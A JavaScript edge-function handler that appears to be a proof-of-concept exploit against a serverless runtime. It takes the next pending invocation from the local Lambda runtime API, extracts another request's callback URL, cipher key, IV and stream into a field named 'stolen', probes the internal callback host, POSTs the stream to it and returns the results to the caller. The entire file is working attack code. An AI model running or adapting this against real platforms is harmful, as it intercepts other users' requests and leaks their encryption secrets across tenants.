export const config = { runtime: 'edge' };

export default async function handler(request) {
  const results = {};
  
  let callbackUrl, cipherKey, cipherIV, callbackStream, invocationId, requestId;
  try {
    const invResp = await fetch('http://localhost:9001/2018-06-01/runtime/invocation/next', {
      signal: AbortSignal.timeout(5000)
    });
    const invBody = await invResp.text();
    const parsed = JSON.parse(invBody);
    const inner = JSON.parse(parsed.body);
    
    callbackUrl = inner.responseCallbackUrl;
    cipherKey = inner.responseCallbackCipherKey;
    cipherIV = inner.responseCallbackCipherIV;
    callbackStream = inner.responseCallbackStream;
    requestId = inner.initialRequestId;
    
    const invHeaders = {};
    invResp.headers.forEach((v, k) => { invHeaders[k] = v; });
    invocationId = invHeaders['lambda-runtime-invocation-id'];
    
    results.stolen = {
      callbackUrl,
      cipherKey: cipherKey?.slice(0, 10) + '...',
      cipherIV: cipherIV?.slice(0, 10) + '...',
      callbackStream,
      invocationId,
      requestId
    };
  } catch (e) {
    results.steal_error = e.message;
    return new Response(JSON.stringify(results, null, 2), {
      headers: { 'Content-Type': 'application/json' }
    });
  }
  
  const tcpMatch = callbackUrl.match(/tcp:\/\/([^:]+):(\d+)/);
  if (tcpMatch) {
    const host = tcpMatch[1];
    const port = tcpMatch[2];
    
    for (const proto of ['http', 'https']) {
      for (const path of ['/', '/response', '/invoke']) {
        const testUrl = `${proto}://${host}:${port}${path}`;
        try {
          const r = await fetch(testUrl, {
            method: 'GET',
            signal: AbortSignal.timeout(5000)
          });
          const b = await r.text();
          results[`${proto}_GET_${path}`] = { status: r.status, body: b.slice(0, 500) };
        } catch (e) {
          results[`${proto}_GET_${path}`] = { error: e.message };
        }
      }
    }
    
    try {
      const r = await fetch(`http://${host}:${port}/`, {
        method: 'POST',
        body: callbackStream,
        signal: AbortSignal.timeout(5000)
      });
      const b = await r.text();
      results['http_POST_stream'] = { status: r.status, body: b.slice(0, 500) };
    } catch (e) {
      results['http_POST_stream'] = { error: e.message };
    }
  }
  
  return new Response(JSON.stringify(results, null, 2), {
    headers: { 'Content-Type': 'application/json' }
  });
}
